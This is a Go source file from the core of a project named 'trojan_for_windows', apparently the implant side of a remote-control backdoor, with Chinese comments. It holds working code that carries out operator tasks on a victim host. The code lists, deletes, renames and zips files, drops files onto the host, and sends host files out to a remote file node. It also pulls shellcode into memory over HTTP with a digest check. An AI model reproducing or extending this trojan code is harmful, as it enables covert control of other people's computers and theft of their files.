package core

import (
	"archive/zip"
	"bytes"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"github.com/gorilla/websocket"
	"io"
	"math"
	"net/http"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"time"
	"trojan_for_windows/config"
	"trojan_for_windows/tools"
)

// dataPlaneClient 复用控制面 profile 的超时/代理/UA 策略；
// 数据面路径仍固定为 /api/v1 + RAPI[i]，不受控制面 mount prefix 影响。
var dataPlaneClient = config.PROFILE.Client("")

// dataPlaneWSHeaders 返回 fileworker WebSocket 握手头（UA + 静态请求头 + 密文能力通告）。
func dataPlaneWSHeaders() http.Header {
	hdr := http.Header{}
	if config.PROFILE.UserAgent != "" {
		hdr.Set("User-Agent", config.PROFILE.UserAgent)
	}
	for k, v := range config.PROFILE.Headers {
		hdr.Set(k, v)
	}
	// 密文格式能力通告：声明本端支持随机 IV 新格式，服务端据此选择回包格式。
	// 旧服务端不认这个头，回包仍是旧格式，本端解得开（解密自动判别格式）。
	hdr.Set(tools.CipherHeader, tools.CipherVersion2)
	return hdr
}

// cipherCapabilityHeader 返回只带密文能力通告的握手头。
//
// 用于不走 dataPlaneWSHeaders 的数据面拨号（BOF 插件取字节、终端节点会话）：
// 这些连接只用到能力通告，不需要 profile 的 UA 与静态头。
func cipherCapabilityHeader() http.Header {
	hdr := http.Header{}
	hdr.Set(tools.CipherHeader, tools.CipherVersion2)
	return hdr
}

// dataPlaneDialer 复用 profile 的超时与代理策略。
func dataPlaneDialer() *websocket.Dialer {
	d := *websocket.DefaultDialer
	// 无条件覆盖：profile=none 时必须清掉 DefaultDialer 自带的
	// ProxyFromEnvironment，否则仍会走环境变量代理。
	d.Proxy = config.PROFILE.ProxyFunc()
	if config.PROFILE.TimeoutSeconds > 0 {
		d.HandshakeTimeout = time.Duration(config.PROFILE.TimeoutSeconds) * time.Second
	}
	return &d
}

// httpErrorMessage 从数据面节点的错误响应里取可读原因。
//
// 节点拒绝（未配置会话密钥、密钥不一致、要求会话密钥等）时回 4xx + 一行
// JSON {"code":"400","message":"..."}；把 message 捞出来呈现给操作员，
// 而不是只报一个状态码。取不到就回状态文本。
func httpErrorMessage(r io.Reader) string {
	body, _ := io.ReadAll(io.LimitReader(r, 1024))
	var m struct {
		Message string `json:"message"`
	}
	if json.Unmarshal(body, &m) == nil && strings.TrimSpace(m.Message) != "" {
		return strings.TrimSpace(m.Message)
	}
	if s := strings.TrimSpace(string(body)); s != "" {
		return s
	}
	return "请求被拒绝"
}

// dialDataPlane 建立数据面 WebSocket 连接；失败时把节点的可读拒绝原因带出来。
// 节点的拒绝发生在升级前（回 4xx），响应体里有原因；拿不到就回底层错误。
func dialDataPlane(u string, hdr http.Header) (*websocket.Conn, error) {
	conn, resp, err := dataPlaneDialer().Dial(u, hdr)
	if err == nil {
		return conn, nil
	}
	if resp != nil && resp.Body != nil {
		defer resp.Body.Close()
		return nil, errors.New(httpErrorMessage(resp.Body))
	}
	return nil, err
}

// resourceAddr 解析任务内容里指定的资源中心地址，为空则回落到编译期默认值。
func resourceAddr(fromTask string) string {
	if fromTask != "" {
		return fromTask
	}
	return config.RSERVER + ":" + config.RPORT
}

// resourceURL 拼出数据面地址（WS 用 ws://，HTTP 用 http://）。
func resourceURL(addr, scheme, route string) string {
	return scheme + "://" + addr + "/api/v1" + route
}

func FormatFileSize(size int64) string {
	const unit = 1024
	if size < unit {
		return fmt.Sprintf("%d B", size)
	}
	exp := int(math.Floor(math.Log(float64(size)) / math.Log(float64(unit))))
	div := int64(math.Pow(float64(unit), float64(exp)))
	fileSizeFloat := float64(size) / float64(div)
	fileSize := math.Round(fileSizeFloat*100) / 100
	unitStr := " KMGTPE"[exp]
	return fmt.Sprintf("%.2f %cB", fileSize, unitStr)
}

// 获取目录
func GetDir(newkey string, task_type string, task_time int64, dir string) {
	// 读取目录内容
	files, err := os.ReadDir(dir)
	rst := "读取成功！"
	if err != nil {
		rst = "无法读取目录内容:" + err.Error()
		TaskRetInfo(newkey, rst, task_time)
		return
	}
	dir_rst := [...][]string{{}, {}}
	// 遍历目录中的文件和文件夹
	for _, file := range files {
		if file.IsDir() {
			//获取文件夹
			f_size := ""
			f_role := ""
			fileinfo, err_info := file.Info()
			if err_info != nil {
				f_size = "未知"
				f_role = "未知"
			}
			f_size = FormatFileSize(fileinfo.Size())
			f_role = fileinfo.Mode().String()

			dir_rst[0] = append(dir_rst[0], file.Name()+"*"+f_size+"*"+f_role)
		} else {
			//获取文件
			f_size := ""
			f_role := ""
			fileinfo, err_info := file.Info()
			if err_info != nil {
				f_size = "未知"
				f_role = "未知"
			}
			f_size = FormatFileSize(fileinfo.Size())
			f_role = fileinfo.Mode().String()
			dir_rst[1] = append(dir_rst[1], file.Name()+"*"+f_size+"*"+f_role)
		}
	}
	rst_json_file, err_json := json.Marshal(dir_rst)
	if err_json != nil {
		rst = "序列化错误！" + err_json.Error()
	}
	//返回执行结果
	TaskRetInfo(newkey, rst, task_time)
	//返回 json 序列化过的二维数组
	rst_str := dir + "|" + string(rst_json_file) // [[文件夹][文件]]
	SendInfo(newkey, config.API[5], rst_str)
	return
}

// targetDirWritable 判断落地目录是否可写。
//
// Windows 目录的「只读」属性只表示资源管理器定制（Desktop / Documents 默认带），
// 不是权限位；Go 把该属性映射成去掉三个写位，按 POSIX 的 0200 判定会把可写目录
// 误判成不可写。Windows 上跳过预检，交给后续 os.Create 的真实写入错误；其它平台
// 仍按写位提前拒绝。
func targetDirWritable(mode os.FileMode) bool {
	if runtime.GOOS == "windows" {
		return true
	}
	return mode&os.ModePerm&os.FileMode(0200) > 0
}

// 以服务器为视角：文件上传功能（把文件投递到目标主机）。
//
// 传输方式由编译期常量 config.FILE_TRANSPORT 定死：HTTP 或 WebSocket 二选一，
// 产物里只有所选传输的一条路径（另一套被编译器裁掉）。
func GetFileOnServer(newkey string, task_type string, task_time int64, target_path string, filename string, credential string, server string) {
	// 目标目录必须存在且可写，否则没有落地路径。
	info_file, err_fileinfo := os.Stat(target_path)
	if err_fileinfo != nil {
		TaskRetInfo(newkey, "目标目录 "+target_path+" 信息获取失败！"+err_fileinfo.Error(), task_time)
		return
	}
	if !targetDirWritable(info_file.Mode()) {
		TaskRetInfo(newkey, "目标目录 "+target_path+" 无法访问", task_time)
		return
	}
	// 落地文件只打开一次，句柄不随分片数增长；
	// 首次写入才打开并截断（O_TRUNC），避免传输尚未开始就破坏目标上的同名文件。
	out, err := os.OpenFile(target_path+filename, os.O_WRONLY|os.O_CREATE|os.O_TRUNC, 0666)
	if err != nil {
		TaskRetInfo(newkey, "打开落地文件失败："+err.Error(), task_time)
		return
	}
	defer out.Close()

	client, err := newFSClient(config.FILE_TRANSPORT, resourceAddr(server), fileRoute(config.FILE_TRANSPORT, true))
	if err != nil {
		TaskRetInfo(newkey, err.Error(), task_time)
		return
	}
	defer client.close()
	// 凭据握手：凭据即握手首帧的加密密钥，文件节点命中后签发一次性会话密钥。
	if err := client.handshake(credential, tools.FSOpPull); err != nil {
		TaskRetInfo(newkey, "文件节点握手失败："+err.Error(), task_time)
		return
	}
	if err := client.pullObject(out, client.totalSize()); err != nil {
		TaskRetInfo(newkey, "文件投递失败："+err.Error(), task_time)
		return
	}
	TaskRetInfo(newkey, "上传成功！", task_time)
}

// fileRoute 按传输方式取数据面路由：WebSocket 走 WS 路由，HTTP 走 HTTP 路由。
//
// 路由下标是后门与文件节点的硬契约（sdk/routes/layout.go）：
// 0 拉取对象 / 1 拉取插件 / 2 推送文件 / 3 HTTP 拉取 / 4 HTTP 推送。
func fileRoute(transport string, pull bool) string {
	if transport == fsTransportWS {
		if pull {
			return config.RAPI[0]
		}
		return config.RAPI[2]
	}
	if pull {
		return config.RAPI[3]
	}
	return config.RAPI[4]
}

// 以服务器为视角，文件下载（把主机上的文件回传给文件节点）。
//
// 传输方式由编译期常量 config.FILE_TRANSPORT 定死：HTTP 或 WebSocket 二选一。
func UpFileToServer(newkey string, task_type string, task_time int64, target_path string, server string, credential string) {
	// 待回传文件必须存在且非空。
	info_file, err_fileinfo := os.Stat(target_path)
	if err_fileinfo != nil {
		TaskRetInfo(newkey, "目标文件 "+target_path+" 信息获取失败！"+err_fileinfo.Error(), task_time)
		return
	}
	//检测文件是否为空
	if info_file.Size() == 0 {
		TaskRetInfo(newkey, "目标文件："+target_path+" 是一个空文件，无法下载", task_time)
		return
	}
	file, err := os.Open(target_path)
	if err != nil {
		TaskRetInfo(newkey, "打开待回传文件失败:"+err.Error(), task_time)
		return
	}
	defer file.Close()

	client, err := newFSClient(config.FILE_TRANSPORT, resourceAddr(server), fileRoute(config.FILE_TRANSPORT, false))
	if err != nil {
		TaskRetInfo(newkey, err.Error(), task_time)
		return
	}
	defer client.close()
	if err := client.handshake(credential, tools.FSOpPush); err != nil {
		TaskRetInfo(newkey, "文件节点握手失败："+err.Error(), task_time)
		return
	}
	if _, err := client.pushObject(file, info_file.Size(), filepath.Base(target_path), ""); err != nil {
		TaskRetInfo(newkey, "文件回传失败："+err.Error(), task_time)
		return
	}
	TaskRetInfo(newkey, "下载成功！", task_time)
}

// 文件删除功能
func DelFile(newkey string, task_type string, task_time int64, target_path string) {
	rst := "文件：" + target_path + " 删除成功！"
	err := os.Remove(target_path)
	if err != nil {
		rst = "删除失败！\n" + err.Error()
	}
	TaskRetInfo(newkey, rst, task_time)
	return
}

// 文件压缩功能
func ZipFile(newkey, task_type string, task_time int64, opt_contents string) {
	opt_info := strings.Split(opt_contents, ",")
	rst := ""
	if len(opt_info) < 2 {
		rst = "参数信息有误！"
		TaskRetInfo(newkey, rst, task_time)
		return
	}
	target_path := opt_info[0]
	zip_filename := filepath.Base(opt_info[1])
	dir_path := tools.FilePathDirForWin(target_path)
	target_file_info, err_stat_t := os.Stat(target_path)
	if err_stat_t != nil {
		rst = "打开目标文件错误！" + err_stat_t.Error()
		TaskRetInfo(newkey, rst, task_time)
		return
	}
	//如果是dir就跳到上一级
	if target_file_info.IsDir() {
		dir_path = tools.FilePathDirForWin(dir_path)
	}
	zip_path_save := filepath.Join(dir_path, zip_filename)
	_, err_stat := os.Stat(zip_path_save)
	if err_stat != nil {
		if os.IsNotExist(err_stat) {
		} else {
			rst = "文件：" + zip_path_save + " 已经存在！"
			TaskRetInfo(newkey, rst, task_time)
			return
		}
	}
	//创建zip文件
	zip_create, err_zip_create := os.Create(zip_path_save)
	if err_zip_create != nil {
		rst = "创建压缩文件错误！" + err_zip_create.Error()
		TaskRetInfo(newkey, rst, task_time)
		return
	}
	defer zip_create.Close()
	//创建zip的writer
	zip_writer := zip.NewWriter(zip_create)
	defer zip_writer.Close()
	if target_file_info.IsDir() {
		err_zip_dir := filepath.Walk(target_path, func(path string, info os.FileInfo, err error) error {
			if err != nil {
				return err
			}

			header, err := zip.FileInfoHeader(info)
			if err != nil {
				return err
			}

			// 使用相对路径（相对于dirName）作为zip中的文件名
			header.Name, err = filepath.Rel(target_path, path)
			if err != nil {
				return err
			}

			// 确保所有文件都有零时间，以便在解压时不会覆盖
			header.Modified = header.Modified.UTC()

			if info.IsDir() {
				header.Name += "/"
			} else {
				// 设置压缩方法
				header.Method = zip.Deflate
			}

			writer, err := zip_writer.CreateHeader(header)
			if err != nil {
				return err
			}

			if !info.IsDir() {
				// 打开文件
				file, err := os.Open(path)
				if err != nil {
					return err
				}
				defer file.Close()

				// 复制文件内容到zip条目
				_, err = io.Copy(writer, file)
				return err
			}
			return nil
		})
		if err_zip_dir != nil {
			rst = "压缩错误" + err_zip_dir.Error()
			TaskRetInfo(newkey, rst, task_time)
			return
		}
		//处理非文件夹
	} else {
		source_file, err_open := os.Open(target_path)
		if err_open != nil {
			rst = "打开目标文件错误" + err_open.Error()
			TaskRetInfo(newkey, rst, task_time)
			return
		}
		defer source_file.Close()
		file_info_t, err_info_t := os.Stat(target_path)
		if err_info_t != nil {
			rst = "获取文件信息错误" + err_info_t.Error()
			TaskRetInfo(newkey, rst, task_time)
			return
		}
		fh, err_fh := zip.FileInfoHeader(file_info_t)
		if err_fh != nil {
			rst = "创建zip文件头错误" + err_fh.Error()
			TaskRetInfo(newkey, rst, task_time)
			return
		}
		fh.Method = zip.Deflate
		//使用源文件名作为归档文件的文件名
		fh.Name = filepath.Base(target_path)
		fh_writer, err_fh_writer := zip_writer.CreateHeader(fh)
		if err_fh_writer != nil {
			rst = "创建fh写入器错误" + err_fh_writer.Error()
			TaskRetInfo(newkey, rst, task_time)
			return
		}
		_, err_copy := io.Copy(fh_writer, source_file)
		if err_copy != nil {
			rst = "写入文件错误！" + err_copy.Error()
			TaskRetInfo(newkey, rst, task_time)
			return
		}
	}
	rst = "压缩文件成功，保存到：" + zip_path_save
	TaskRetInfo(newkey, rst, task_time)
	return
}

// 文件重命名功能
func Rename(newkey string, task_type string, task_time int64, opt_contents string) {
	opt_info := strings.Split(opt_contents, ",")
	rst := ""
	if len(opt_info) < 2 {
		rst = "参数信息有误！"
		TaskRetInfo(newkey, rst, task_time)
		return
	}
	old_path := opt_info[0]
	target_path := opt_info[1]
	file_list, err_dir := os.ReadDir(tools.FilePathDirForWin(old_path))
	if err_dir != nil {
		rst = err_dir.Error()
		TaskRetInfo(newkey, rst, task_time)
		return
	}
	for _, file := range file_list {
		if file.Name() == filepath.Base(target_path) {
			rst = "目标目录存在同名文件,或文件夹，无法用此名称重命名！"
			TaskRetInfo(newkey, rst, task_time)
			return
		}
	}
	err_rename := os.Rename(old_path, target_path)
	if err_rename != nil {
		// 失败必须就此收尾：继续往下走会用「重命名成功」覆盖这条错误结果
		// （结果按令牌回写同一行，后一条覆盖前一条），操作员看到的就是假的成功。
		rst = err_rename.Error()
		TaskRetInfo(newkey, rst, task_time)
		return
	}
	rst = "文件重命名成功！"
	TaskRetInfo(newkey, rst, task_time)
	return
}

// 创建文件夹功能
func MakeDir(newkey string, task_type string, task_time int64, opt_contents string) {
	rst := ""
	_, err_info := os.Stat(opt_contents)
	if err_info == nil {
		// 路径已存在：直接回报，不去 mkdir 让 OS 抛一句含义不清的原始错误。
		rst = "文件或目录已经存在！"
		TaskRetInfo(newkey, rst, task_time)
		return
	}
	if !os.IsNotExist(err_info) {
		// 查不到、且原因不是「不存在」：按真实原因回报，不误报成「已经存在」。
		rst = "检查目标路径失败：" + err_info.Error()
		TaskRetInfo(newkey, rst, task_time)
		return
	}
	err_create := os.Mkdir(opt_contents, os.ModePerm)
	if err_create != nil {
		rst = err_create.Error()
		TaskRetInfo(newkey, rst, task_time)
		return
	}
	rst = "创建目录成功！"
	TaskRetInfo(newkey, rst, task_time)
	return
}

// HttpPullToMemory 按任务给定的数据面地址与 HTTP 拉取路由，把 shellcode 对象拉取到内存。
// 凭据走握手；对原始 hex 文本做 SHA256，与任务第 5 段比对；解码后返回二进制。
//
// 这条链路固定走 HTTP（任务内容里带的就是 HTTP 拉取路由），与文件收发的
// 编译期传输选择无关。
func HttpPullToMemory(server, route, credential, wantSha string, maxBinary int64) ([]byte, error) {
	client, err := newFSClient(fsTransportHTTP, resourceAddr(server), route)
	if err != nil {
		return nil, err
	}
	defer client.close()
	if err := client.handshake(credential, tools.FSOpPull); err != nil {
		return nil, err
	}
	totalHex := client.totalSize()

	var out bytes.Buffer
	var carry byte
	haveCarry := false
	hasher := sha256.New()
	received := int64(0)
	err = client.pullStream(totalHex, func(offset int64, data []byte) error {
		hasher.Write(data)
		received += int64(len(data))
		if int64(out.Len())+int64(len(data))/2 > maxBinary {
			return fmt.Errorf("载荷超过上限")
		}
		return appendHex(&out, data, &carry, &haveCarry)
	})
	if err != nil {
		return nil, err
	}
	if haveCarry {
		return nil, fmt.Errorf("hex 长度不是偶数")
	}
	if totalHex > 0 && received != totalHex {
		return nil, fmt.Errorf("hex 长度不一致")
	}
	if wantSha == "" || !strings.EqualFold(hex.EncodeToString(hasher.Sum(nil)), wantSha) {
		return nil, fmt.Errorf("载荷摘要不匹配")
	}
	return out.Bytes(), nil
}

// appendHex 流式解码 hex，跨分片保留奇数半字节；忽略空白。
func appendHex(out *bytes.Buffer, src []byte, carry *byte, haveCarry *bool) error {
	for _, c := range src {
		if c == ' ' || c == '\t' || c == '\r' || c == '\n' {
			continue
		}
		v := hexValue(c)
		if v < 0 {
			return fmt.Errorf("非法 hex 字符")
		}
		if *haveCarry {
			out.WriteByte((*carry << 4) | byte(v))
			*haveCarry = false
		} else {
			*carry = byte(v)
			*haveCarry = true
		}
	}
	return nil
}

func hexValue(c byte) int {
	switch {
	case c >= '0' && c <= '9':
		return int(c - '0')
	case c >= 'a' && c <= 'f':
		return int(c-'a') + 10
	case c >= 'A' && c <= 'F':
		return int(c-'A') + 10
	}
	return -1
}
